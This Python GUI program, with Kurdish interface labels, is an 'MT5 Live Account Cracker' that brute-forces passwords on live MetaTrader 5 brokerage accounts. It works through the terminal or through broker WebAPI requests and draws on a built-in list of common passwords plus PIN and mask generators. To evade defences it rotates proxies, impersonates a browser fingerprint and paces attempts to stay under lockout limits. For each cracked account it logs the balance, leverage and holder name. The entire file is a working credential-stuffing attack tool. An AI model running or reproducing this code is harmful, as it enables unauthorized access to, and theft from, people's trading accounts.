#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
MT5 Live Account Cracker — terminal + WebAPI, proxy rotation.
pip install requests curl_cffi MetaTrader5
"""

import json, os, queue, random, re, string, subprocess, threading, time
import tkinter as tk
import tkinter.simpledialog
from tkinter import ttk, filedialog, messagebox

try:
    from curl_cffi import requests as RQ
    _S = lambda: RQ.Session(impersonate="chrome")
except Exception:
    import requests as RQ
    _S = lambda: RQ.Session()

try:
    import MetaTrader5 as mt5
    HAS_MT5 = True
except Exception:
    HAS_MT5 = False

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/124.0 Safari/537.36")

BUILTIN = """123456 12345678 123456789 password Password123 qwerty 111111
forex trader Trader123 Mt5demo demo Demo1234 abc123 abcd1234 000000
admin invest investor MetaTrader meta123 1q2w3e4r Qwerty123 P@ssw0rd
Aa123456 Aa123456789 123123 121212 654321 112233 777777 888888 999999
forex123 trader123 trade123 gold123 trading123 Money123 Crypto123""".split()

ALNUM = string.ascii_lowercase + string.digits


def gen_passwords(mode, custom, pin_len, mask):
    if mode == "builtin":
        yield from BUILTIN
    elif mode == "pin":
        from itertools import product
        for n in range(4, pin_len + 1):
            for t in product("0123456789", repeat=n):
                yield "".join(t)
    elif mode == "mask":
        for m in mask.split(","):
            m = m.strip()
            if m:
                for _ in range(50):
                    yield "".join(random.choice("0123456789") if c == "?" else c for c in m)
    elif mode == "custom":
        for line in custom.splitlines():
            if line.strip():
                yield line.strip()


def classify_web(txt, code):
    if code == 429:
        return -1
    try:
        d = json.loads(txt)
    except Exception:
        return 0 if code == 200 and "error" not in txt.lower() else -1
    rc = str(d.get("retcode", ""))
    if rc == "0" or "answer" in d:
        return 0
    if rc == "3":
        return 3
    return -1


class App:
    def __init__(self, root):
        self.root = root
        root.title("MT5 Live Cracker")
        root.geometry("1000x700")
        root.configure(bg="#14181f")
        self.stop = threading.Event()
        self.hits = []
        self.work = os.path.join(os.path.expanduser("~"), "mt5crack")
        os.makedirs(self.work, exist_ok=True)
        self.term = None
        self._header()
        self._body()
        self._log()

    # ---------- UI ----------
    def _header(self):
        b = tk.Frame(self.root, bg="#0f1217", height=92)
        b.pack(fill="x"); b.pack_propagate(False)
        cv = tk.Canvas(b, width=76, height=76, bg="#0f1217", highlightthickness=0)
        cv.pack(side="left", padx=(16, 10), pady=8)
        self._logo(cv)
        t = tk.Frame(b, bg="#0f1217"); t.pack(side="left", pady=16)
        tk.Label(t, text="MetaTrader 5", bg="#0f1217", fg="#fff",
                 font=("Segoe UI", 17, "bold")).pack(anchor="w")
        tk.Label(t, text="Live account brute-forcer  •  proxy rotation  •  lockout aware",
                 bg="#0f1217", fg="#6c7787", font=("Segoe UI", 9)).pack(anchor="w")

    def _logo(self, cv):
        p = os.path.join(os.path.dirname(os.path.abspath(__file__)), "mt5_logo.png")
        if os.path.exists(p):
            try:
                self._img = tk.PhotoImage(file=p)
                cv.create_image(38, 38, image=self._img); return
            except Exception:
                pass
        cx = cy = 38; r = 30; d = r * 0.52
        for dx, dy, c in ((-d, -d, "#F7D117"), (d, -d, "#2F9FE0"), (0, d, "#2FA84F")):
            cv.create_oval(cx+dx-r*.6, cy+dy-r*.6, cx+dx+r*.6, cy+dy+r*.6, fill=c, outline="")
        cv.create_text(cx, cy, text="5", fill="#fff", font=("Segoe UI", 32, "bold"))

    def _body(self):
        w = tk.Frame(self.root, bg="#14181f"); w.pack(fill="x", padx=12, pady=(10, 0))
        left = tk.LabelFrame(w, text=" پەیوەندی ", bg="#1a1f27", fg="#9fb0c5", bd=1)
        left.pack(side="left", fill="both", expand=True, padx=(0, 8))
        right = tk.LabelFrame(w, text=" کاندیدەکان ", bg="#1a1f27", fg="#9fb0c5", bd=1)
        right.pack(side="left", fill="both", expand=True)

        def row(p, lb, dv=""):
            f = tk.Frame(p, bg="#1a1f27"); f.pack(fill="x", padx=8, pady=2)
            tk.Label(f, text=lb, bg="#1a1f27", fg="#8b9aad", width=15, anchor="w",
                     font=("Segoe UI", 9)).pack(side="left")
            e = tk.Entry(f, bg="#0f1319", fg="#e6edf5", insertbackground="#fff",
                         bd=0, font=("Consolas", 9))
            e.insert(0, dv); e.pack(side="left", fill="x", expand=True, ipady=3)
            return e

        self.transport = tk.StringVar(value="term")
        tf = tk.Frame(left, bg="#1a1f27"); tf.pack(fill="x", padx=8, pady=3)
        for v, l in (("term", "تێرمیناڵ (باشترین)"), ("web", "WebAPI")):
            tk.Radiobutton(tf, text=l, value=v, variable=self.transport, bg="#1a1f27",
                           fg="#c7d4e2", selectcolor="#0f1319", activebackground="#1a1f27",
                           command=self._sync).pack(side="left")

        self.e_term = row(left, "terminal64.exe",
                          r"C:\Program Files\MetaTrader 5\terminal64.exe")
        self.e_server = row(left, "سێرڤەر (ڕاستەقینە)", "Broker-Live")
        self.e_login = row(left, "لۆگین (دەستپێک)", "50000000")
        self.e_count = row(left, "ژمارەی لۆگین", "1")
        self.e_proxy = row(left, "فایلی پرۆکسی", "proxies.txt")
        self.e_switch = row(left, "گۆڕینی پرۆکسی هەر", "100")
        self.e_delay = row(left, "چاوەڕوانی (چرکە)", "2.0")
        self.e_lock = row(left, "هەوڵ بەر لە وەستان", "5")
        self.e_pause = row(left, "ماوەی وەستان (چرکە)", "600")
        self.e_thr = row(left, "thread (تەنها WebAPI)", "4")

        self.mode = tk.StringVar(value="builtin")
        mf = tk.Frame(right, bg="#1a1f27"); mf.pack(fill="x", padx=8, pady=3)
        for v, l in (("builtin", "وشە"), ("pin", "PIN"), ("mask", "mask"), ("custom", "تایبەت")):
            tk.Radiobutton(mf, text=l, value=v, variable=self.mode, bg="#1a1f27",
                           fg="#c7d4e2", selectcolor="#0f1319", activebackground="#1a1f27",
                           command=self._sync).pack(side="left")
        self.e_pin = row(right, "درێژی PIN", "6")
        self.e_mask = row(right, "mask", "?d?d?d?d,?d?d?d?d?d?d")
        tk.Label(right, text="? = ژمارە   ?d = پیت   ?D = پیت یان ژمارە   (بە کۆما جیاکەرەوە)",
                 bg="#1a1f27", fg="#5f6d80", font=("Segoe UI", 8)).pack(anchor="w", padx=10)
        self.txt_c = tk.Text(right, height=4, bg="#0f1319", fg="#e6edf5", bd=0,
                             font=("Consolas", 9))
        self.txt_c.pack(fill="x", padx=8, pady=4)

        bb = tk.Frame(self.root, bg="#14181f"); bb.pack(fill="x", padx=12, pady=8)
        for t, c, col in (("▶  دەستپێکردن", self.start, "#1f8f4e"),
                          ("■  وەستان", self.halt, "#8f2f2f"),
                          ("تاقیکردنەوە", self.probe, "#4a4f5a"),
                          ("پاشەکەوت", self.save, "#4a4f5a")):
            tk.Button(bb, text=t, command=c, bg=col, fg="white", bd=0, padx=12, pady=6,
                      font=("Segoe UI", 9, "bold"), activebackground=col).pack(side="left", padx=3)

    def _log(self):
        f = tk.Frame(self.root, bg="#14181f"); f.pack(fill="both", expand=True, padx=12, pady=(0, 12))
        self.log = tk.Text(f, bg="#0b0e12", fg="#c9d6e3", bd=0, font=("Consolas", 9))
        sb = tk.Scrollbar(f, command=self.log.yview)
        self.log.configure(yscrollcommand=sb.set)
        self.log.pack(side="left", fill="both", expand=True); sb.pack(side="right", fill="y")
        for t, c in (("hit", "#4ade80"), ("err", "#f87171"), ("dim", "#5f6d80")):
            self.log.tag_config(t, foreground=c)

    def _sync(self):
        web = self.transport.get() == "web"
        self.e_term.configure(state="normal" if not web else "disabled")
        self.e_thr.configure(state="normal" if web else "disabled")

    # ---------- helpers ----------
    def out(self, m, tag=None):
        self.log.insert("end", m + "\n", tag or ()); self.log.see("end")

    def proxies(self):
        p = self.e_proxy.get().strip()
        if p and os.path.exists(p):
            return [l.strip() for l in open(p) if l.strip() and not l.startswith("#")]
        return []

    def kill_term(self):
        subprocess.run(["taskkill", "/F", "/IM", "terminal64.exe"],
                       capture_output=True)

    def launch_term(self, proxy):
        if not HAS_MT5:
            raise RuntimeError("pip install MetaTrader5")
        self.kill_term(); time.sleep(0.8)
        ini = os.path.join(self.work, "crack.ini")
        with open(ini, "w") as f:
            f.write("[Common]\n")
            if proxy:
                m = re.match(r"(\w+)://(?:([^:@]+):([^@]+)@)?([^:]+):(\d+)", proxy)
                if m:
                    f.write("ProxyEnable=1\n")
                    f.write(f"ProxyType={m.group(1).upper()}\n")
                    f.write(f"ProxyServer={m.group(4)}:{m.group(5)}\n")
                    if m.group(2):
                        f.write(f"ProxyLogin={m.group(2)}\n")
                        f.write(f"ProxyPassword={m.group(3)}\n")
        subprocess.Popen([self.e_term.get().strip(), "/portable", f"/config:{ini}"])
        time.sleep(4)
        if not mt5.initialize(path=self.e_term.get().strip(), portable=True, timeout=40000):
            self.out(f"[!] attach نەکرا: {mt5.last_error()}", "err")
            return False
        return True

    # ---------- run ----------
    def start(self):
        self.stop.clear()
        pws = list(gen_passwords(self.mode.get(), self.txt_c.get("1.0", "end"),
                                 int(self.e_pin.get() or 6), self.e_mask.get()))
        logins = [int(self.e_login.get() or 0) + i for i in range(int(self.e_count.get() or 1))]
        if not pws:
            return messagebox.showwarning("!", "هیچ کاندیدێک نییە")
        self.out(f"[*] {len(logins)}×{len(pws):,} هەوڵ — {self.transport.get()}", "dim")
        tgt = self._run_term if self.transport.get() == "term" else self._run_web
        threading.Thread(target=tgt, args=(logins, pws), daemon=True).start()

    def halt(self):
        self.stop.set(); self.out("[!] وەستان", "err")

    def _hit(self, lg, pw, info):
        self.hits.append((lg, pw))
        self.out(f"[+] HIT  {lg}:{pw}\n    {info}", "hit")

    # --- terminal engine (real accounts, proxy aware) ---
    def _run_term(self, logins, pws):
        pl = self.proxies()
        switch = max(1, int(self.e_switch.get() or 100))
        delay = float(self.e_delay.get() or 2)
        lock = int(self.e_lock.get() or 0)
        pause = int(self.e_pause.get() or 0)
        proxy = random.choice(pl) if pl else None
        if not self.launch_term(proxy):
            return
        n = 0
        try:
            for lg in logins:
                for pw in pws:
                    if self.stop.is_set():
                        return
                    if n and n % switch == 0 and pl:
                        mt5.shutdown()
                        proxy = random.choice(pl)
                        self.out(f"[*] پرۆکسی نوێ {proxy}", "dim")
                        if not self.launch_term(proxy):
                            time.sleep(10); continue
                    if lock and n and n % lock == 0 and pause:
                        self.out(f"[*] وەستان {pause}s (خۆپارێزی لە قفڵ)", "dim")
                        for _ in range(pause):
                            if self.stop.is_set():
                                return
                            time.sleep(1)
                    ok = mt5.login(lg, password=pw, server=self.e_server.get().strip(),
                                   timeout=25000)
                    n += 1
                    if ok:
                        i = mt5.account_info()
                        if i:
                            self._hit(lg, pw,
                                      f"balance={i.balance} {i.currency} lev=1:{i.leverage} "
                                      f"trade={i.trade_allowed} name={i.name}")
                    else:
                        code, msg = mt5.last_error()
                        if code != -6:
                            self.out(f"[~] {code} {msg}", "dim")
                        elif n % 25 == 0:
                            self.out(f"[.] {n} | {lg}:{pw} | -6", "dim")
                    time.sleep(random.uniform(delay * .7, delay * 1.3))
        finally:
            mt5.shutdown(); self.kill_term()
            self.out(f"[*] تەواو {n} هەوڵ، {len(self.hits)} هیت", "dim")

    # --- web engine ---
    def _run_web(self, logins, pws):
        pl = self.proxies()
        delay = float(self.e_delay.get() or 2)
        lock = int(self.e_lock.get() or 0)
        pause = int(self.e_pause.get() or 0)
        host = self.e_server.get().strip()
        url = "https://" + host + "/"
        q = queue.Queue()
        for lg in logins:
            for pw in pws:
                q.put((lg, pw))
        done = [0]; lk = threading.Lock()

        def run():
            s = _S()
            while not self.stop.is_set():
                try:
                    lg, pw = q.get_nowait()
                except queue.Empty:
                    return
                pr = random.choice(pl) if pl else None
                body = {"version": "5000", "agent": "iPhone", "login": lg,
                        "password": pw, "type": "real"}
                kw = {"timeout": 25, "headers": {"User-Agent": UA,
                      "Content-Type": "application/json"}}
                if pr:
                    kw["proxies"] = {"http": pr, "https": pr}
                v = -1
                for _ in range(3):
                    try:
                        r = s.post(url, data=json.dumps(body), **kw)
                        v = classify_web(r.text, r.status_code)
                        if v != -1:
                            if v == 0:
                                self._hit(lg, pw, r.text[:160])
                            break
                    except Exception as e:
                        self.out(f"[~] {e}", "dim")
                    time.sleep(1.5)
                with lk:
                    done[0] += 1; n = done[0]
                if v == 3 and n % 50 == 0:
                    self.out(f"[.] {n} | {lg}:{pw}", "dim")
                if lock and n % lock == 0 and pause:
                    time.sleep(pause)
                time.sleep(random.uniform(delay * .6, delay * 1.4))
            s.close()

        ts = [threading.Thread(target=run, daemon=True) for _ in range(max(1, int(self.e_thr.get() or 1)))]
        [t.start() for t in ts]; [t.join() for t in ts]
        self.out(f"[*] تەواو {done[0]} هەوڵ، {len(self.hits)} هیت", "dim")

    # ---------- misc ----------
    def probe(self):
        lg = int(self.e_login.get() or 0)
        if self.transport.get() == "term":
            if self.launch_term((self.proxies() or [None])[0]):
                ok = mt5.login(lg, password=self.e_login.get(), server=self.e_server.get().strip())
                self.out(f"[probe] login={ok} err={mt5.last_error()}", "dim")
                mt5.shutdown()
        else:
            try:
                r = _S().post("https://" + self.e_server.get().strip() + "/",
                              data=json.dumps({"version": "5000", "agent": "iPhone",
                                               "login": lg, "password": "x", "type": "real"}),
                              timeout=20, headers={"User-Agent": UA,
                                                   "Content-Type": "application/json"})
                self.out(f"[probe] {r.status_code} {r.text[:300]}", "dim")
            except Exception as e:
                self.out(f"[probe] {e}", "err")

    def save(self):
        p = filedialog.asksaveasfilename(defaultextension=".txt")
        if p:
            open(p, "w", encoding="utf-8").write("\n".join(f"{a}:{b}" for a, b in self.hits))
            self.out(f"[*] {len(self.hits)} هیت پاشەکەوت کرا", "dim")


if __name__ == "__main__":
    r = tk.Tk(); App(r); r.mainloop()